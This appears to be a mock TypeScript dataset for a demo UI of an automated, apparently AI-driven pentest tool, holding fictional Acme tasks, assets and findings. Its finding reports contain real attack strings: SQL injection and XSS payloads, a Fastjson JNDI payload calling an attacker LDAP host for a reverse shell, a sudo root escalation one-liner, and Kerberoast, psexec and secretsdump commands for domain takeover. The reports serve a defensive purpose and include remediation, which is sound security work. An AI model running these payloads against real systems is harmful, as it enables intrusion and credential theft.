// Rich mock dataset for the Vercel demo (NEXT_PUBLIC_MOCK=1). Shapes track the
// current backend contract in lib/api.ts + lib/types.ts. All data is static and
// self-consistent (one company "Acme", a few tasks, findings, exploration graph,
// sessions/activity, traffic, agents, etc.) so every page looks populated.

import type {
  Activity,
  AdminAuditLog,
  AdminUser,
  Agent,
  AgentDetail,
  Asset,
  Audit,
  AuthMe,
  Company,
  Conversation,
  ConvTokenSummary,
  DailyTokenBucket,
  Edge,
  Finding,
  FindingAsset,
  InterceptApprovalRow,
  InterceptAudit,
  InterceptPending,
  InterceptRule,
  LLMPoolStatus,
  LLMProfile,
  LLMRecordItem,
  LLMTask,
  MCPServer,
  MCPTool,
  MissingSkill,
  NoiseProfile,
  NoiseProfileLimits,
  NoiseSnapshot,
  PromptVar,
  PromptVersion,
  SessionTokenUsage,
  Settings,
  SkillCall,
  SkillItem,
  Stats,
  Task,
  TaskCategory,
  TaskCoverageLedger,
  TaskNode,
  TaskTemplate,
  TaskTestObject,
  TaskThreatModel,
  TokenTotal,
  TokenUsage,
  Tool,
  TrafficDetail,
  TrafficHost,
  TrafficResp,
  WorkspaceEntry,
} from "@/lib/types";

const T = (iso: string) => iso; // readability helper for timestamps

// ── Tasks ──────────────────────────────────────────────────────────────────
export const ACTIVE_TASK = "t-acme-web";

export const tasks: Task[] = [
  {
    id: "t-acme-web",
    category_id: 1,
    category_name: "External assessment",
    description: "External pentest of the Acme website and admin (acme.com)",
    goal: "Gain admin access to acme.com and confirm that sensitive user data can be read.",
    status: "running",
    created_at: T("2026-07-24T09:12:00Z"),
    created_unix: 1785489120,
    last_activity: T("2026-07-26T03:58:22Z"),
    last_activity_unix: 1785643102,
    paused: false,
    active: true,
    in_flight: 3,
    findings: { critical: 1, high: 2, medium: 1, low: 0 },
    stalled: false,
    goals_total: 5,
    goals_met: 2,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    tokens: { input_tokens: 1284500, output_tokens: 96320, cache_read_tokens: 890400, cache_write_tokens: 132000 },
  },
  {
    id: "t-acme-api",
    category_id: 2,
    category_name: "API focus",
    description: "Broken access control and injection testing of api.acme.com",
    goal: "Assess the broken access control (IDOR) and injection risk of the order/user APIs on api.acme.com.",
    status: "running",
    created_at: T("2026-07-25T14:05:00Z"),
    created_unix: 1785592500,
    last_activity: T("2026-07-26T03:40:10Z"),
    last_activity_unix: 1785642010,
    paused: false,
    active: false,
    in_flight: 2,
    findings: { critical: 0, high: 1, medium: 1, low: 0 },
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web"],
    tokens: { input_tokens: 642300, output_tokens: 51200, cache_read_tokens: 401000, cache_write_tokens: 60000 },
  },
  {
    id: "t-shop-pay",
    category_id: 2,
    category_name: "API focus",
    description: "shop.acme.com payment and order flow",
    goal: "Assess broken access control, amount tampering, and race condition risk in the payment and order APIs.",
    status: "paused",
    created_at: T("2026-07-22T08:30:00Z"),
    created_unix: 1785313800,
    last_activity: T("2026-07-23T18:40:10Z"),
    last_activity_unix: 1785436810,
    paused: true,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "paused",
    llm_profile_id: 2,
    llm_profile_ids: [2, 1],
    active_llm_profile_id: 2,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web", "t-acme-api"],
    tokens: { input_tokens: 233000, output_tokens: 18700, cache_read_tokens: 120000, cache_write_tokens: 22000 },
  },
  {
    id: "t-vpn-edge",
    category_id: 1,
    category_name: "External assessment",
    description: "External attack surface recon (VPN / edge services)",
    goal: "Identify exploitable edge services exposed by acme.com.",
    status: "done",
    created_at: T("2026-07-18T08:00:00Z"),
    created_unix: 1784966400,
    completed_at: T("2026-07-20T22:11:00Z"),
    completed_unix: 1785190260,
    last_activity: T("2026-07-20T22:11:00Z"),
    last_activity_unix: 1785190260,
    paused: false,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 3,
    goals_met: 3,
    engine_mode: "idle",
    llm_profile_id: 1,
    llm_profile_ids: [1],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    tokens: { input_tokens: 512000, output_tokens: 40100, cache_read_tokens: 300000, cache_write_tokens: 41000 },
  },
];

export const taskCategories: TaskCategory[] = [
  {
    id: 1,
    name: "External assessment",
    task_count: 2,
    created_at: T("2026-07-18T08:00:00Z"),
    updated_at: T("2026-07-25T08:00:00Z"),
  },
  {
    id: 2,
    name: "API focus",
    task_count: 2,
    created_at: T("2026-07-19T08:00:00Z"),
    updated_at: T("2026-07-24T08:00:00Z"),
  },
];

export const taskTemplates: TaskTemplate[] = [
  {
    id: 1,
    name: "External web pentest",
    description:
      "Black-box penetration testing of the target's internet-facing attack surface, covering sites, APIs, and common admin entry points.",
    goal: "Identify and verify security issues that could lead to unauthorized access, sensitive data exposure, or server compromise.",
    created_at: T("2026-07-20T08:00:00Z"),
    updated_at: T("2026-07-25T08:00:00Z"),
  },
  {
    id: 2,
    name: "API broken access control focus",
    description: "Focused testing of the target API's authentication, object-level authorization, and role boundaries.",
    goal: "Determine whether IDOR, horizontal privilege escalation, vertical privilege escalation, and bulk data access risks exist.",
    created_at: T("2026-07-19T08:00:00Z"),
    updated_at: T("2026-07-24T08:00:00Z"),
  },
];

export const getTask = (id: string) => tasks.find((t) => t.id === id);

const grandTotal: TokenTotal = tasks.reduce(
  (a, t) => ({
    input_tokens: a.input_tokens + (t.tokens?.input_tokens ?? 0),
    output_tokens: a.output_tokens + (t.tokens?.output_tokens ?? 0),
    cache_read_tokens: a.cache_read_tokens + (t.tokens?.cache_read_tokens ?? 0),
    cache_write_tokens: a.cache_write_tokens + (t.tokens?.cache_write_tokens ?? 0),
  }),
  { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
);

// ── Stats ──────────────────────────────────────────────────────────────────
export function stats(
  taskId?: string,
  state: { tasks?: readonly Task[]; findings?: readonly Finding[]; activeTask?: string } = {},
): Stats & { active_task?: unknown } {
  const taskList = state.tasks ?? tasks;
  const findingList = state.findings ?? findings;
  const base: Stats = {
    assets: assets.length,
    engine_mode: "exploring",
    llm_configured: true,
    roe_enabled: true,
    findings_confirmed: findingList.filter((f) => f.severity !== "low").length,
  };
  const selectedTaskID = taskId ?? state.activeTask ?? ACTIVE_TASK;
  const t = taskList.find((item) => item.id === selectedTaskID);
  if (!t) return base;
  return {
    ...base,
    engine_mode: t.engine_mode ?? "idle",
    findings_confirmed: findingList.filter((f) => f.task_id === t.id).length,
    active_task: {
      id: t.id,
      in_flight: t.in_flight,
      goals_total: t.goals_total,
      goals_met: t.goals_met,
      engine_mode: t.engine_mode,
      paused: t.paused,
    },
  };
}

// ── Company + Assets (new unified model) ─────────────────────────────────────
export const companies: Company[] = [
  {
    id: 1,
    name: "Acme Corp",
    logo: "",
    asset_count: 18,
    scope: [
      { id: 1, company_id: 1, kind: "domain", domain: "acme.com", raw: "acme.com", reason: "Root domain" },
      { id: 2, company_id: 1, kind: "cidr", net: "203.0.113.0/24", raw: "203.0.113.0/24" },
      { id: 3, company_id: 1, kind: "ip", net: "198.51.100.20", raw: "198.51.100.20" },
    ],
  },
];

export const assets: Asset[] = [
  {
    id: 1,
    type: "root_domain",
    company_id: 1,
    task_ids: [1],
    domain: "acme.com",
    root_domain: "acme.com",
    icp: "ICP-2021-88421",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-07-26T02:00:00Z"),
  },
  {
    id: 2,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "www.acme.com",
    root_domain: "acme.com",
    record_type: "CNAME",
    record_value: "acme.com",
    last_seen: T("2026-07-26T02:01:00Z"),
  },
  {
    id: 3,
    type: "subdomain",
    company_id: 1,
    task_ids: [2],
    domain: "api.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.11"],
    last_seen: T("2026-07-26T02:02:00Z"),
  },
  {
    id: 4,
    type: "subdomain",
    company_id: 1,
    task_ids: [3],
    domain: "shop.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.12"],
    last_seen: T("2026-07-26T02:03:00Z"),
  },
  {
    id: 5,
    type: "subdomain",
    company_id: 1,
    task_ids: [4],
    domain: "vpn.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["198.51.100.20"],
    last_seen: T("2026-07-20T02:00:00Z"),
  },
  {
    id: 6,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "admin.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-07-26T02:04:00Z"),
  },
  {
    id: 7,
    type: "ip",
    company_id: 1,
    task_ids: [1, 2],
    ip: "203.0.113.10",
    c_segment: "203.0.113.0",
    open_ports: [
      { port: 80, service: "http" },
      { port: 443, service: "https" },
      { port: 22, service: "ssh" },
    ],
    last_seen: T("2026-07-26T02:05:00Z"),
  },
  {
    id: 8,
    type: "ip",
    company_id: 1,
    task_ids: [2],
    ip: "203.0.113.11",
    c_segment: "203.0.113.0",
    open_ports: [{ port: 443, service: "https" }],
    last_seen: T("2026-07-26T02:06:00Z"),
  },
  {
    id: 9,
    type: "ip",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    c_segment: "198.51.100.0",
    open_ports: [
      { port: 443, service: "https" },
      { port: 500, service: " isakmp" },
    ],
    last_seen: T("2026-07-20T02:00:00Z"),
  },
  {
    id: 10,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "203.0.113.10",
    port: 443,
    service_type: "https",
    service_name: "nginx/1.24.0",
    last_seen: T("2026-07-26T02:07:00Z"),
  },
  {
    id: 11,
    type: "service",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    port: 22,
    service_type: "ssh",
    service_name: "OpenSSH 8.9p1",
    last_seen: T("2026-07-20T02:00:00Z"),
  },
  {
    id: 12,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.com",
    app_name: "Acme website",
    category: "corp",
    status_code: 200,
    content_length: 48213,
    page_title: "Acme Corp — Corporate website",
    technologies: ["Nginx", "React", "Cloudflare"],
    favicon_mmh3: "-1580860059",
    last_seen: T("2026-07-26T02:08:00Z"),
  },
  {
    id: 13,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.com",
    app_name: "Admin console",
    category: "admin",
    status_code: 200,
    content_length: 12044,
    page_title: "Acme Admin login",
    technologies: ["Nginx", "Vue", "Element-UI"],
    last_seen: T("2026-07-26T02:09:00Z"),
  },
  {
    id: 14,
    type: "app",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com",
    app_name: "REST API",
    category: "api",
    status_code: 401,
    content_length: 45,
    page_title: "",
    technologies: ["Kong", "Node.js"],
    last_seen: T("2026-07-26T02:10:00Z"),
  },
  {
    id: 15,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com/v1/orders",
    method: "GET",
    status_code: 200,
    params: [
      { name: "id", in: "query" },
      { name: "page", in: "query" },
    ],
    last_seen: T("2026-07-26T02:11:00Z"),
  },
  {
    id: 16,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com/v1/users/me",
    method: "GET",
    status_code: 200,
    last_seen: T("2026-07-26T02:12:00Z"),
  },
  {
    id: 17,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.com/login",
    method: "POST",
    status_code: 200,
    params: [{ name: "username" }, { name: "password" }],
    last_seen: T("2026-07-26T02:13:00Z"),
  },
  {
    id: 18,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.com/search",
    method: "GET",
    status_code: 200,
    params: [{ name: "q", in: "query" }],
    last_seen: T("2026-07-26T02:14:00Z"),
  },
  // Internal assets (lateral discovery from DMZ → internal network)
  {
    id: 19,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.0.20.15",
    c_segment: "10.0.20.0",
    open_ports: [
      { port: 80, service: "http" },
      { port: 22, service: "ssh" },
    ],
    last_seen: T("2026-07-25T15:40:00Z"),
  },
  {
    id: 20,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.10",
    c_segment: "10.10.10.0",
    open_ports: [
      { port: 88, service: "kerberos" },
      { port: 389, service: "ldap" },
      { port: 445, service: "smb" },
    ],
    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 21,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.5",
    c_segment: "10.10.10.0",
    open_ports: [{ port: 445, service: "smb" }],
    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 22,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.20",
    c_segment: "10.10.10.0",
    open_ports: [{ port: 8080, service: "http-proxy" }],
    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 23,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.20",
    port: 8080,
    service_type: "http",
    service_name: "Jenkins 2.289",
    last_seen: T("2026-07-25T21:35:00Z"),
  },
  {
    id: 24,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.10",
    port: 445,
    service_type: "smb",
    service_name: "Windows Server 2019 DC",
    last_seen: T("2026-07-25T23:55:00Z"),
  },
  {
    id: 25,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "http://10.10.10.20:8080",
    app_name: "Jenkins (internal)",
    category: "ci",
    status_code: 200,
    content_length: 14200,
    page_title: "Jenkins Dashboard",
    technologies: ["Jenkins", "Java"],
    last_seen: T("2026-07-25T21:35:00Z"),
  },
  {
    id: 26,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "http://10.10.10.20:8080/script",
    method: "GET",
    status_code: 200,
    last_seen: T("2026-07-25T21:35:00Z"),
  },
];

export const assetCounts: Record<string, number> = assets.reduce<Record<string, number>>((m, a) => {
  m[a.type] = (m[a.type] ?? 0) + 1;
  return m;
}, {});

// assetRef turns an asset id into the asset reference attached to a finding (label uses the same order as the
// backend's coverageNodeLabel: URL > domain > IP > app name). The "by asset" view's tree hangs findings onto assets
// through these references.
function assetRef(id: number): FindingAsset {
  const asset = assets.find((candidate) => candidate.id === id);
  if (!asset) throw new Error(`mock assetRef: unknown asset ${id}`);
  return {
    id: String(id),
    type: asset.type,
    label: asset.url || asset.domain || asset.ip || asset.app_name || String(id),
  };
}

// ── Findings ─────────────────────────────────────────────────────────────────
export const findings: Finding[] = [
  {
    id: "f-1",
    assets: [assetRef(18)],
    vulnclass: "SQL Injection",
    name: "Error-based SQL injection in the website search endpoint",
    severity: "high",
    status: "pending",
    report_state: "submitted",
    report:
      '## Overview\n\nThe `q` parameter of `www.acme.com/search` has an **error-based SQL injection** (MSSQL), allowing the database version, schema, and even sensitive data to be read.\n\n## Impact\n\n- The schema and user/order data of the `acme_prod` database can be read\n- Error echoing makes exploitation quick to build, so the risk is high\n\n## Reproduction\n\n1. Trigger the error-based injection:\n\n```\nGET /search?q=1\' AND 1=CONVERT(int,@@version)--\n```\n\n2. The response echoes an MSSQL version error, confirming the injection\n3. Enumerate the databases further: `sqlmap -u "https://www.acme.com/search?q=1" --dbs`\n\n## Remediation\n\n- Switch everything to parameterized/prepared statements and eliminate string concatenation\n- Disable detailed error echoing in production\n- Give the database account least privilege and disable dangerous extensions like `xp_cmdshell`\n',
    summary: "Error-based SQL injection in the q parameter of www.acme.com/search",
    evidence:
      "GET /search?q=1' AND 1=CONVERT(int,@@version)-- → returns an MSSQL version error; the schema can be read.",
    intent_id: "i-2",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-26T01:20:00Z"),
  },
  {
    id: "f-2",
    assets: [assetRef(15)],
    vulnclass: "IDOR",
    severity: "high",
    status: "pending",
    report_state: "accepted",
    summary: "api.acme.com/v1/orders?id= allows reading other users' orders (broken access control)",
    evidence:
      "Changing id=1001 to id=1002 returns another user's order (including shipping address and phone number), with no ownership check.",
    intent_id: "i-5",
    task_id: "t-acme-api",
    task_description: "Broken access control and injection testing of api.acme.com",
    ts: T("2026-07-26T02:44:00Z"),
  },
  {
    id: "f-3",
    assets: [assetRef(3)],
    vulnclass: "Weak JWT",
    severity: "high",
    status: "pending",
    summary: "The API JWT uses a weak secret and can be brute-forced offline and forged",
    evidence: "HS256, secret 'secret', cracked by john in 5 seconds → any sub can be forged for broken access control.",
    task_id: "t-acme-api",
    task_description: "Broken access control and injection testing of api.acme.com",
    ts: T("2026-07-26T03:02:00Z"),
  },
  {
    id: "f-4",
    assets: [assetRef(18)],
    vulnclass: "Reflected XSS",
    severity: "medium",
    status: "pending",
    report_state: "duplicate",
    summary: "The search page does not escape the q parameter, allowing reflected XSS",
    evidence: "q=<script>alert(document.domain)</script> is echoed verbatim in the result title.",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T22:10:00Z"),
  },
  {
    id: "f-5",
    assets: [assetRef(2)],
    vulnclass: "Exposed .git",
    severity: "medium",
    status: "pending",
    summary: "www.acme.com exposes the .git directory, allowing source code recovery",
    evidence:
      "GET /.git/HEAD → 200; git-dumper recovers the backend source code and a database connection-string comment.",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T20:30:00Z"),
  },
  {
    id: "f-6",
    assets: [assetRef(17)],
    vulnclass: "Default Credentials",
    severity: "high",
    status: "pending",
    summary: "admin.acme.com admin uses the default credentials admin/admin123",
    evidence: "Login succeeds, reaching the admin console where users and orders can be managed.",
    intent_id: "i-3",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-26T03:50:00Z"),
  },
  {
    id: "f-7",
    assets: [assetRef(17)],
    vulnclass: "Open Redirect",
    severity: "low",
    status: "pending",
    report_state: "rejected",
    summary: "Arbitrary redirect via the next parameter after login",
    evidence: "/login?next=https://evil.example redirects (302) to an external site after login.",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T19:12:00Z"),
  },
  {
    id: "f-8",
    assets: [assetRef(17)],
    vulnclass: "Missing Rate Limit",
    severity: "medium",
    status: "pending",
    summary: "The login endpoint has no rate limit and can be brute-forced",
    evidence: "1000 attempts/minute with no lockout and no CAPTCHA.",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T18:40:00Z"),
  },
  {
    id: "f-9",
    assets: [assetRef(16)],
    vulnclass: "Verbose Error",
    severity: "low",
    status: "pending",
    summary: "API 500 returns a stack trace, leaking paths and the framework version",
    evidence: "Triggering a 500 returns a Node.js stack trace, leaking absolute paths and dependency versions.",
    task_id: "t-acme-api",
    task_description: "Broken access control and injection testing of api.acme.com",
    ts: T("2026-07-25T23:05:00Z"),
  },
  {
    id: "f-10",
    assets: [assetRef(4)],
    vulnclass: "Outdated Component",
    severity: "medium",
    status: "pending",
    summary: "shop uses an outdated component with a known RCE",
    evidence: "Fingerprinting identifies component v2.3.1, matching the CVE-2024-xxxx deserialization RCE.",
    task_id: "t-shop-pay",
    task_description: "shop.acme.com payment and order flow",
    ts: T("2026-07-23T15:00:00Z"),
  },
  // ── High-risk findings along the external → internal depth chain (active task) ──
  {
    id: "f-11",
    vulnclass: "Hardcoded Credentials",
    severity: "high",
    status: "pending",
    summary: "Hardcoded database credentials sa/Acme@2021 leaked in source code",
    evidence:
      "git-dumper recovers config.php from www.acme.com/.git, which contains a plaintext DB password later confirmed reusable on the internal network.",
    intent_id: "ig",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T20:36:00Z"),
  },
  {
    id: "f-12",
    assets: [assetRef(4)],
    vulnclass: "Deserialization RCE",
    name: "Fastjson deserialization RCE in the shop storefront",
    severity: "critical",
    status: "confirmed",
    report_state: "submitted",
    report:
      '## Overview\n\nThe `/api/import` endpoint of `shop.acme.com` uses **Fastjson 1.2.24** to parse user-controlled JSON with `safeMode` disabled, allowing an arbitrary class to be specified via `@type` to trigger **JNDI injection → remote command execution**.\n\n## Impact\n\n- An unauthenticated attacker can run arbitrary commands on the DMZ web server (`www-data@dmz-web01`)\n- Combined with later privilege escalation, it becomes a pivot into the internal network\n\n## Reproduction\n\n1. Build a JNDI payload:\n\n```json\n{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}\n```\n\n2. `POST /api/import` with `Content-Type: application/json`\n3. The target calls back to dnslog and lands a reverse shell\n\n## Remediation\n\n- Upgrade Fastjson to **1.2.83+** and enable `safeMode`\n- Add authentication and origin validation to `/api/import`\n- Egress restrictions: forbid business servers from initiating outbound LDAP/RMI connections\n',
    summary: "Fastjson 1.2.24 deserialization RCE on shop.acme.com",
    evidence:
      "POST /api/import with a JNDI payload (@type:JdbcRowSetImpl) → calls back to dnslog and lands a reverse shell (www-data@dmz-web01).",
    intent_id: "i7",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T15:40:00Z"),
  },
  {
    id: "f-13",
    assets: [assetRef(19)],
    vulnclass: "Privilege Escalation",
    severity: "high",
    status: "pending",
    summary: "A sudo NOPASSWD misconfiguration on the DMZ foothold allows local privilege escalation to root",
    evidence:
      "sudo -l shows (ALL) NOPASSWD: /usr/bin/python3 → sudo python3 -c 'os.setuid(0);os.system(\"/bin/sh\")' gets root directly.",
    intent_id: "i8",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T16:20:00Z"),
  },
  {
    id: "f-14",
    assets: [assetRef(19), assetRef(21)],
    vulnclass: "Network Segmentation",
    severity: "medium",
    status: "pending",
    summary: "A dual-homed DMZ host connects directly to the internal network, breaking boundary isolation",
    evidence:
      "dmz-web01's second NIC is on 10.10.10.0/24, reaching the domain controller/file server/Jenkins directly from the DMZ and bypassing network segmentation.",
    intent_id: "i9",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T21:00:00Z"),
  },
  {
    id: "f-15",
    assets: [assetRef(26)],
    vulnclass: "Unauthenticated RCE",
    severity: "high",
    status: "pending",
    summary: "Unauthenticated Script Console remote command execution on the internal Jenkins",
    evidence:
      "GET /script runs Groovy without login: 'whoami'.execute().text → SYSTEM; and exports the domain account acme\\svc_deploy from the credentials store.",
    intent_id: "i11",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T21:50:00Z"),
  },
  {
    id: "f-16",
    assets: [assetRef(21)],
    vulnclass: "Kerberoasting",
    severity: "high",
    status: "pending",
    summary: "The service account svc_sql is Kerberoastable and has a weak password",
    evidence:
      "GetUserSPNs requests a TGS for svc_sql; hashcat -m 13100 cracks Sql@2020 offline, and the account belongs to the SQL admin group.",
    intent_id: "i12",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-25T23:20:00Z"),
  },
  {
    id: "f-17",
    assets: [assetRef(20)],
    vulnclass: "Domain Compromise",
    name: "Full control of internal domain controller DC01 (Domain Admin)",
    severity: "critical",
    status: "confirmed",
    report:
      "## Overview\n\nAfter gaining a DMZ foothold via the external Fastjson RCE, then privilege escalation through sudo, dual-NIC pivoting, and the unauthenticated Jenkins RCE, the domain account `svc_deploy` was obtained; it belongs to **Domain Admins**, ultimately giving full control of domain controller **DC01**.\n\n## Impact\n\n- Domain administrator privileges obtained, controlling every host and account in the domain\n- `secretsdump` exports all domain NTLM hashes (including `krbtgt`), allowing golden tickets for long-term persistence\n- Internal objective achieved\n\n## Reproduction\n\n1. Log in as `svc_deploy` and dump the hashes:\n\n```\npsexec.py acme/svc_deploy@10.10.10.10\nsecretsdump.py acme/svc_deploy@10.10.10.10\n```\n\n2. Obtain SYSTEM on DC01 and export every hash in the domain\n\n## Remediation\n\n- Tighten service account privileges, remove them from Domain Admins, and enforce tiering\n- Reset `krbtgt` twice in a row and rotate service accounts to strong passwords\n- Fix the DMZ → internal boundary isolation and the RCE/privilege-escalation chain above\n",
    summary: "Took over domain controller DC01 (Domain Admin) — internal objective achieved",
    evidence:
      "svc_deploy belongs to Domain Admins; psexec.py logs into DC01 as it to get SYSTEM, and secretsdump exports all domain NTLM hashes (including krbtgt), achieving control of the objective.",
    intent_id: "i13",
    task_id: "t-acme-web",
    task_description: "External pentest of the Acme website and admin",
    ts: T("2026-07-26T00:20:00Z"),
  },
];

// ── Exploration graph (active task) ──────────────────────────────────────────
// Current model: the root is fact/state=origin (rendered as "start"); payload is a JSON string,
// goal reads text and everything else reads summary. Structure: root → goal (spawns) → intent (spawns) → fact/finding (yields),
// finding → goal (proves), hint → intent (derived_from).
const P = (o: Record<string, string>) => JSON.stringify(o);

export const explorationGraph: { nodes: TaskNode[]; edges: Edge[] } = {
  nodes: [
    {
      id: "root",
      type: "fact",
      payload: P({ summary: "Root: acme.com external → internal depth pentest" }),
      priority: 0,
      state: "origin",
      origin: "system",
      ts: T("2026-07-24T09:12:00Z"),
    },

    // ── Goals (broken down by the goals agent, escalating to internal targets as findings accumulate) ──
    {
      id: "g1",
      type: "goal",
      payload: P({ text: "Gain admin access to acme.com" }),
      priority: 9,
      state: "met",
      origin: "goals",
      ts: T("2026-07-24T09:13:00Z"),
    },
    {
      id: "g2",
      type: "goal",
      payload: P({ text: "Read sensitive user data" }),
      priority: 8,
      state: "open",
      origin: "goals",
      ts: T("2026-07-24T09:13:00Z"),
    },
    {
      id: "g3",
      type: "goal",
      payload: P({ text: "Break through the DMZ from the internet and establish an internal foothold" }),
      priority: 9,
      state: "met",
      origin: "goals",
      ts: T("2026-07-25T14:10:00Z"),
    },
    {
      id: "g4",
      type: "goal",
      payload: P({ text: "Move laterally internally and take over the internal target, domain controller DC01" }),
      priority: 10,
      state: "met",
      origin: "goals",
      ts: T("2026-07-25T20:00:00Z"),
    },

    // ── Layer 1 · External recon / external vulnerabilities ──
    {
      id: "i1",
      type: "intent",
      payload: P({ summary: "acme.com subdomain enumeration and port scanning" }),
      priority: 6,
      state: "done",
      origin: "planner",
      ts: T("2026-07-24T09:20:00Z"),
    },
    {
      id: "i2",
      type: "intent",
      payload: P({ summary: "Admin default/weak password testing" }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-07-26T03:30:00Z"),
    },
    {
      id: "i3",
      type: "intent",
      payload: P({ summary: "Enumerate admin features and user data APIs" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-07-26T03:55:00Z"),
    },
    {
      id: "i4",
      type: "intent",
      payload: P({ summary: "SQL injection probing on the www.acme.com/search page" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T22:00:00Z"),
    },
    {
      id: "i5",
      type: "intent",
      payload: P({ summary: "Broken access control (IDOR) testing of the api.acme.com order API" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-07-26T02:30:00Z"),
    },
    {
      id: "ig",
      type: "intent",
      payload: P({ summary: "www.acme.com .git source leak and hardcoded credential extraction" }),
      priority: 7,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T20:20:00Z"),
    },

    // ── Layer 2 · Breach the DMZ and establish a foothold ──
    {
      id: "i6",
      type: "intent",
      payload: P({ summary: "shop.acme.com component fingerprinting and CVE correlation" }),
      priority: 7,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T14:20:00Z"),
    },
    {
      id: "i7",
      type: "intent",
      payload: P({ summary: "Trigger the shop deserialization RCE and get a reverse shell" }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T15:10:00Z"),
    },
    {
      id: "i8",
      type: "intent",
      payload: P({ summary: "Local info gathering on the DMZ foothold and privilege escalation to root" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T16:00:00Z"),
    },

    // ── Layer 3 · Internal lateral movement in depth (multi-layer testing) ──
    {
      id: "i9",
      type: "intent",
      payload: P({ summary: "Use the foothold as a pivot for internal host discovery" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T20:30:00Z"),
    },
    {
      id: "i10",
      type: "intent",
      payload: P({ summary: "Internal credential reuse and password spraying" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-07-26T03:40:00Z"),
    },
    {
      id: "i11",
      type: "intent",
      payload: P({ summary: "Unauthenticated Groovy script execution (RCE) on the internal Jenkins" }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T21:30:00Z"),
    },
    {
      id: "i12",
      type: "intent",
      payload: P({ summary: "Kerberoast the domain service accounts and crack them offline" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T22:40:00Z"),
    },
    {
      id: "i13",
      type: "intent",
      payload: P({ summary: "Log in with domain admin credentials and take control of domain controller DC01" }),
      priority: 10,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T23:50:00Z"),
    },

    // ── Facts ──
    {
      id: "fa1",
      type: "fact",
      payload: P({ summary: "Discovered subdomain admin.acme.com (Element-UI admin)" }),
      priority: 0,
      state: "open",
      origin: "work#1",
      ts: T("2026-07-24T09:40:00Z"),
    },
    {
      id: "fa2",
      type: "fact",
      payload: P({ summary: "The search page's q parameter is an error-based injection point (MSSQL)" }),
      priority: 0,
      state: "open",
      origin: "work#4",
